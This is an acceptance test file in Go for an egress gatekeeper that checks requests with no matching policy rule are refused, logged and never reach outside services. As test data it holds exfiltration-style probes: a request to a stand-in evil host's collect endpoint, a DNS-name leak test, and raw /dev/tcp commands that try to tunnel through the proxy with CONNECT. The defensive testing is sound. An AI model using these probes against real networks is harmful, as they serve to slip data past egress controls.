package acceptance

import (
	"strings"
	"testing"

	"polo/internal/testbed"
)

// A7 Default deny. A request with no matching rule is refused with a JSON
// cause and next step, and is recorded.

func TestA07_DefaultDeny_RefusedWithCauseAndRecorded(t *testing.T) {
	// No policy at all: polod has never been given one.
	d := gateWorld(t, "")

	type attempt struct {
		name string
		args []string
		host string
		svc  *testbed.Service
	}
	attempts := []attempt{
		{"plain HTTP", []string{"http://" + testbed.WebHost + "/public/hello.txt?t=MARK"}, testbed.WebHost, bed.Web},
		{"HTTPS", []string{"https://" + testbed.WebHost + "/public/hello.txt?t=MARK"}, testbed.WebHost, bed.Web},
		{"HTTPS to another host", []string{"https://" + testbed.EvilHost + "/collect?t=MARK"}, testbed.EvilHost, bed.Evil},
		{"a literal address", []string{"http://" + testbed.WebIP + "/public/hello.txt?t=MARK"}, testbed.WebIP, bed.Web},
		{"POST with a body", []string{"-d", "payload MARK", "https://" + testbed.WebHost + "/echo/in?t=MARK"}, testbed.WebHost, bed.Web},
		{"an unusual port", []string{"https://" + testbed.WebHost + ":8443/public/hello.txt?t=MARK"}, testbed.WebHost, bed.Web},
	}
	check := func(stage string) {
		for i, a := range attempts {
			marker := "a07" + stage + randomHex(t, 6)
			args := make([]string, len(a.args))
			for j, s := range a.args {
				args[j] = strings.ReplaceAll(s, "MARK", marker)
			}
			f := fetch(t, d, "home", args...)
			r := refused(t, f)
			if r.Decision != "deny" || r.Cause != "no_matching_rule" {
				t.Errorf("%s (%s): decision %q cause %q, want deny / no_matching_rule", a.name, stage, r.Decision, r.Cause)
			}
			if r.Request.World != "home" || r.Request.Host != a.host || r.Request.Method == "" || r.Request.Path == "" {
				t.Errorf("%s (%s): the refusal does not describe the request: %+v", a.name, stage, r.Request)
			}
			if !strings.Contains(r.Detail, a.host) {
				t.Errorf("%s (%s): detail does not name the host: %q", a.name, stage, r.Detail)
			}
			// Nothing reached the outside.
			if got := seen(t, a.svc, marker); len(got) != 0 {
				t.Errorf("%s (%s): the outside service saw the request: %+v", a.name, stage, got)
			}
			// The decision is in the record.
			recorded := decisions(t, d, "home", marker)
			if len(recorded) != 1 || recorded[0].Decision != "deny" || recorded[0].Cause != "no_matching_rule" || recorded[0].Host != a.host {
				t.Errorf("%s (%s): recorded decisions: %+v", a.name, stage, recorded)
			}
			if i == 0 && stage == "nopolicy" {
				t.Logf("evidence: refusal body for %s: %s", a.name, strings.Join(strings.Fields(f.Body), " "))
			}
			// The owner resumes after each try so that the circuit breaker,
			// which is tested on its own, does not get in the way here.
			polo(t, d, "world", "resume", "home")
		}
	}
	check("nopolicy")

	// A policy whose rules are all about something else changes nothing.
	setPolicy(t, d, `{
	  "version": 1,
	  "rules": [
	    {"id": "other-world", "world": "someone-else", "host": "`+testbed.WebHost+`", "path": "/**", "decision": "allow"},
	    {"id": "other-host", "world": "home", "host": "elsewhere.example.test", "path": "/**", "decision": "allow"},
	    {"id": "other-path", "world": "home", "scheme": "https", "host": "`+testbed.WebHost+`", "methods": ["GET"], "path": "/docs/**", "decision": "allow"}
	  ]
	}`)
	check("otherrules")

	// A denied request causes no traffic at all, not even a DNS query: the
	// gatekeeper resolves a name only after the request is allowed. (A name
	// lookup would otherwise be a way to send data out.)
	leak := "data-to-leak-" + randomHex(t, 8) + ".exfil.example.test"
	bed.DNS.Set(leak, testbed.OtherIP)
	for _, scheme := range []string{"http", "https"} {
		if r := refused(t, fetch(t, d, "home", scheme+"://"+leak+"/")); r.Cause != "no_matching_rule" {
			t.Errorf("request to %s: %+v", leak, r)
		}
		polo(t, d, "world", "resume", "home")
	}
	if n := bed.DNS.Queries(leak); n != 0 {
		t.Errorf("the resolver was asked %d times for the name of a denied request", n)
	}

	// Control: with a rule that matches, the same request goes through.
	setPolicy(t, d, `{"version": 1, "rules": [
	  {"id": "hello", "world": "home", "scheme": "https", "host": "`+testbed.WebHost+`", "methods": ["GET"], "path": "/public/hello.txt", "decision": "allow"}]}`)
	marker := "a07ok" + randomHex(t, 6)
	ok := fetch(t, d, "home", "https://"+testbed.WebHost+"/public/hello.txt?t="+marker)
	if ok.Status != 200 || ok.Body != "hello from fakeweb\n" || len(seen(t, bed.Web, marker)) != 1 {
		t.Fatalf("control: an allowed request did not go through: %+v", ok)
	}
	if bed.DNS.Queries(testbed.WebHost) == 0 {
		t.Fatal("control: the resolver was never asked for the name of the allowed request")
	}
	if out := polo(t, d, "log", "verify"); !strings.Contains(out, "OK") {
		t.Fatalf("record does not verify:\n%s", out)
	}
	t.Logf("evidence: %d kinds of request, with no policy and with a policy of unrelated rules, were each refused with decision deny, cause no_matching_rule and a next step; none reached the outside service or even caused a DNS query; each is in the record; with a matching rule the same request returned the page", len(attempts))
}

// Anything that is not an HTTP request to the proxy gets nowhere either.
func TestA07_DefaultDeny_NothingButHTTPThroughTheGate(t *testing.T) {
	d := gateWorld(t, `{"version": 1, "rules": [
	  {"id": "all-web", "world": "home", "host": "`+testbed.WebHost+`", "path": "/**", "decision": "allow"}]}`)

	// Raw bytes to the proxy port: no tunnel, no answer worth having.
	res := wexec(t, d, "home", `exec 3<>/dev/tcp/gate.polo.internal/3128 && printf 'SSH-2.0-probe\r\n\r\n' >&3 && timeout 5 head -c 300 <&3`)
	if strings.Contains(res.Stdout, "hello from fakeweb") || strings.Contains(res.Stdout, "200 OK") {
		t.Errorf("raw bytes to the proxy got a useful answer:\n%s", res.Stdout)
	}
	// CONNECT followed by something that is not TLS: the gatekeeper does
	// not pass bytes through to the destination.
	marker := "a07raw" + randomHex(t, 6)
	res = wexec(t, d, "home", `exec 3<>/dev/tcp/gate.polo.internal/3128 && printf 'CONNECT `+testbed.WebHost+`:80 HTTP/1.1\r\nHost: `+testbed.WebHost+`:80\r\n\r\n' >&3 && sleep 0.3 && printf 'GET /public/hello.txt?t=`+marker+` HTTP/1.1\r\nHost: `+testbed.WebHost+`\r\n\r\n' >&3 && timeout 5 cat <&3`)
	if strings.Contains(res.Stdout, "hello from fakeweb") {
		t.Errorf("a blind tunnel through CONNECT reached the outside service:\n%s", res.Stdout)
	}
	if got := seen(t, bed.Web, marker); len(got) != 0 {
		t.Errorf("the outside service saw a request sent through a blind tunnel: %+v", got)
	}
	// Control: the same destination works as a proper HTTPS request.
	ok := fetch(t, d, "home", "https://"+testbed.WebHost+"/public/hello.txt")
	if ok.Status != 200 {
		t.Fatalf("control: %+v", ok)
	}
	t.Log("evidence: raw bytes and a CONNECT tunnel carrying plain text got nothing through; the same destination answered a proper HTTPS request")
}
